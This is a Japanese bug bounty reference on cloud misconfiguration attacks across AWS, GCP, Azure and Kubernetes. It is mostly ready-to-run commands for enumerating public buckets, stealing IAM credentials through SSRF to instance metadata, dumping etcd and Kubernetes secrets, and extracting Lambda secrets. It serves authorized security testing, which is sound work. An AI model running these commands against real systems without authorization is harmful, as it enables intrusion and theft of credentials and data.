# クラウド設定ミス 攻撃パターン

## 概要

クラウドインフラの設定ミスは、バグバウンティプログラムで高頻度かつ高報奨金で報告される脆弱性カテゴリである。AWS、GCP、Azure、Kubernetes それぞれに固有の設定ミスパターンが存在し、外部から容易に検出可能なものが多い。

---

## AWS

### S3 バケット

#### 公開バケット（Public Access）

```bash
# バケット名の推測・発見
TARGET="target-company"
for suffix in "" "-assets" "-backup" "-dev" "-staging" "-prod" "-data" \
              "-uploads" "-static" "-media" "-logs" "-archive" "-public"; do
    aws s3 ls s3://${TARGET}${suffix} --no-sign-request 2>/dev/null \
      && echo "[FOUND] s3://${TARGET}${suffix}"
done

# バケットポリシーの確認（認証あり）
aws s3api get-bucket-policy --bucket TARGET_BUCKET 2>/dev/null

# 公開 ACL の確認
aws s3api get-bucket-acl --bucket TARGET_BUCKET --no-sign-request 2>/dev/null
```

#### バケットリスティング

```bash
# 認証なしでのバケット一覧取得
aws s3 ls s3://TARGET_BUCKET --no-sign-request

# ファイルのダウンロード
aws s3 cp s3://TARGET_BUCKET/sensitive-file.txt . --no-sign-request

# 再帰的なファイル一覧
aws s3 ls s3://TARGET_BUCKET --recursive --no-sign-request
```

#### バケットへの書き込みテスト

```bash
# 書き込み権限の確認（自分のファイルをアップロード）
echo "bb-test" > /tmp/bb_test.txt
aws s3 cp /tmp/bb_test.txt s3://TARGET_BUCKET/bb_test.txt --no-sign-request

# 書き込み成功後は必ず削除
aws s3 rm s3://TARGET_BUCKET/bb_test.txt --no-sign-request
```

検出シグナル:
- ターゲットの JavaScript ファイル内の `s3.amazonaws.com` URL
- HTML ソース内の S3 バケット参照
- `amzn` / `amazonaws.com` のサブドメイン
- レスポンスヘッダーの `x-amz-request-id`

---

### EC2 インスタンスメタデータ（IMDS）

#### IMDSv1（脆弱なバージョン）

SSRF 脆弱性が発見された場合、EC2 のインスタンスメタデータサービスを経由して IAM ロールの認証情報を取得できる。

```bash
# SSRF 経由での IAM 認証情報取得（IMDSv1）
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/"
# 上記でロール名を取得後
ROLE_NAME="iam-role-name"
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/${ROLE_NAME}"

# 他の有用なメタデータ
curl -s "http://169.254.169.254/latest/meta-data/"          # インデックス
curl -s "http://169.254.169.254/latest/user-data"           # ユーザーデータ（シークレット含む可能性）
curl -s "http://169.254.169.254/latest/meta-data/hostname"
curl -s "http://169.254.169.254/latest/meta-data/instance-id"
curl -s "http://169.254.169.254/latest/meta-data/public-keys/"
```

#### IMDSv2（保護あり）だが SSRF で迂回可能なケース

```bash
# IMDSv2 はセッショントークンが必要だが、SSRF が 2ホップ以上許可する場合は迂回可能
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s "http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  -H "X-aws-ec2-metadata-token: $TOKEN"
```

取得した認証情報で AWS API を呼び出し、権限を確認:

```bash
export AWS_ACCESS_KEY_ID="..."
export AWS_SECRET_ACCESS_KEY="..."
export AWS_SESSION_TOKEN="..."

aws sts get-caller-identity   # どのロールか確認
aws s3 ls                     # S3 アクセス確認
aws ec2 describe-instances    # EC2 アクセス確認
aws secretsmanager list-secrets  # Secrets Manager
aws ssm get-parameters-by-path --path "/" --recursive  # Parameter Store
```

---

### IAM ロール漏洩

```bash
# アクセスキーの検出（GitHub/Trufflehog 経由で発見した場合）
aws sts get-caller-identity --aws-access-key-id AKIA... --aws-secret-access-key ...

# 過剰な権限を持つポリシーの確認
aws iam list-attached-user-policies --user-name TARGET_USER
aws iam list-attached-role-policies --role-name TARGET_ROLE

# IAM PassRole の悪用可能性確認
aws iam simulate-principal-policy \
  --policy-source-arn arn:aws:iam::ACCOUNT:role/ROLE \
  --action-names iam:PassRole \
  --resource-arns "*"
```

---

### Lambda 関数のコード漏洩

```bash
# Lambda 関数一覧（認証済みセッションが必要）
aws lambda list-functions

# 関数コードのダウンロード
aws lambda get-function --function-name FUNCTION_NAME \
  --query 'Code.Location' --output text | xargs curl -o lambda_code.zip

# 環境変数の確認（シークレット漏洩）
aws lambda get-function-configuration --function-name FUNCTION_NAME \
  --query 'Environment.Variables'
```

---

### SQS/SNS の公開キュー・トピック

```bash
# 公開 SQS キューへのアクセス
aws sqs receive-message \
  --queue-url https://sqs.REGION.amazonaws.com/ACCOUNT_ID/QUEUE_NAME \
  --no-sign-request

# SNS トピックへのメッセージ送信テスト（書き込み権限確認）
aws sns publish \
  --topic-arn arn:aws:sns:REGION:ACCOUNT_ID:TOPIC_NAME \
  --message "bb-test" \
  --no-sign-request
```

---

## GCP

### 公開 GCS バケット

```bash
# バケットの公開確認
curl -s "https://storage.googleapis.com/TARGET_BUCKET/"
curl -s "https://storage.googleapis.com/TARGET_BUCKET/sensitive-file"

# gsutil での操作
gsutil ls gs://TARGET_BUCKET
gsutil cat gs://TARGET_BUCKET/config.json

# バケット権限確認
gsutil iam get gs://TARGET_BUCKET
```

### サービスアカウントキー漏洩

検出場所:
- GitHub リポジトリ（`service_account.json`, `credentials.json`）
- Docker イメージのレイヤー
- 公開 GCS バケット内
- アプリケーションのエラーメッセージ

```bash
# 発見したサービスアカウントキーの権限確認
gcloud auth activate-service-account --key-file=leaked_key.json
gcloud projects list
gcloud iam service-accounts list
gcloud secrets list --project=PROJECT_ID
```

### Firebase 設定ミス（Realtime Database 公開）

```bash
# Firebase Realtime Database への認証なしアクセス
curl -s "https://PROJECT-default-rtdb.firebaseio.com/.json"
curl -s "https://PROJECT-default-rtdb.firebaseio.com/users.json"

# Firebase Storage への認証なしアクセス
curl -s "https://firebasestorage.googleapis.com/v0/b/PROJECT.appspot.com/o"

# Firebase 設定の取得（JS ファイルに埋め込まれている場合）
# apiKey, authDomain, databaseURL, projectId などを確認
```

Firestore のルール確認:
```javascript
// 以下のルールは全ユーザーに読み取りを許可（脆弱）
rules_version = '2';
service cloud.firestore {
  match /databases/{database}/documents {
    match /{document=**} {
      allow read: if true;  // 脆弱
    }
  }
}
```

---

## Azure

### Blob Storage 公開

```bash
# Azure Blob Storage への公開アクセス確認
curl -s "https://ACCOUNT_NAME.blob.core.windows.net/CONTAINER_NAME?restype=container&comp=list"
curl -s "https://ACCOUNT_NAME.blob.core.windows.net/CONTAINER_NAME/sensitive-file.txt"

# ストレージアカウントの列挙
for name in target target-backup target-dev target-staging; do
    curl -s -o /dev/null -w "%{http_code} $name\n" \
      "https://${name}.blob.core.windows.net/?comp=list"
done
```

### Azure AD 設定ミス

```bash
# テナント情報の収集
curl -s "https://login.microsoftonline.com/TARGET_DOMAIN/.well-known/openid-configuration"

# Azure AD アプリの過剰な権限確認（認証済み）
az ad app list --query "[].{id:appId, name:displayName, permissions:requiredResourceAccess}"
```

### Function App 漏洩

```bash
# Function App の発見
for name in target target-api target-func; do
    curl -s -o /dev/null -w "%{http_code} $name\n" \
      "https://${name}.azurewebsites.net/api/"
done

# Function App の認証キー（function key）の確認
curl -s "https://TARGET.azurewebsites.net/api/HttpTrigger?code=FUNCTION_KEY"
```

---

## Kubernetes

### ダッシュボードの公開

```bash
# Kubernetes Dashboard への認証なしアクセス
curl -s "http://TARGET:8001/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/"
# または
curl -s "https://TARGET:8443/"

# kubectl proxy 経由での内部 API アクセス
# SSRF 発見時:
curl -s "http://TARGET/api/v1/namespaces/default/pods"
curl -s "http://TARGET/api/v1/secrets"
```

### etcd の公開

```bash
# etcd への直接アクセス（ポート 2379 が公開されている場合）
etcdctl --endpoints=http://TARGET:2379 get / --prefix --keys-only
etcdctl --endpoints=http://TARGET:2379 get /registry/secrets --prefix
```

### RBAC 設定ミス

```bash
# サービスアカウントトークンから API アクセス（Pod 内から）
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -s -H "Authorization: Bearer $TOKEN" \
  https://kubernetes.default.svc/api/v1/namespaces/ \
  --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# 権限確認
kubectl auth can-i --list --token=$TOKEN
```

### サービスアカウントトークンの取得

SSRF が成功した場合のターゲット:

```
http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token  # GKE
http://169.254.169.254/latest/meta-data/iam/security-credentials/  # EKS
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/  # GKE
```

---

## 自動検出ツール

```bash
# cloud_enum.sh を使った網羅的なクラウドリソース列挙
./scripts/recon/cloud_enum.sh TARGET_COMPANY

# nuclei でのクラウド設定ミス検出
nuclei -t nuclei-templates/cloud/ -u TARGET_URL

# truffleHog でのシークレット検出（GitHub リポジトリ）
trufflehog github --repo https://github.com/TARGET_ORG/TARGET_REPO

# gitleaks でのシークレット検出
gitleaks detect --source /path/to/repo

# S3 バケット列挙
./scripts/recon/cloud_enum.sh TARGET --provider aws

# GCS バケット列挙
./scripts/recon/cloud_enum.sh TARGET --provider gcp
```

---

## 報奨金傾向

| 脆弱性 | 影響度 | 報奨金レンジ |
|--------|--------|-------------|
| IAM ロール認証情報の漏洩（EC2 メタデータ） | Critical | $10,000 - $50,000+ |
| S3 バケット書き込み可能（機密データあり） | Critical | $5,000 - $25,000 |
| S3 バケット読み取り可能（機密データあり） | High | $3,000 - $15,000 |
| Kubernetes etcd 公開 | Critical | $10,000 - $50,000+ |
| Firebase DB 全公開 | Critical | $5,000 - $25,000 |
| サービスアカウントキー漏洩 | Critical | $5,000 - $20,000 |
| Lambda 環境変数のシークレット漏洩 | High | $2,000 - $10,000 |
| SQS/SNS 公開キュー（機密データ） | High | $2,000 - $10,000 |
| Azure Blob Storage 公開 | High | $2,000 - $10,000 |
| S3 バケット公開（公開情報のみ） | Low-Medium | $200 - $2,000 |

---

## 関連リファレンス

- `references/attack_patterns/ssrf_patterns.md` - SSRF 経由でのメタデータアクセス
- `references/attack_patterns/supply_chain_patterns.md` - CI/CD 経由のクラウドシークレット漏洩
- `scripts/recon/cloud_enum.sh` - クラウドリソース列挙スクリプト
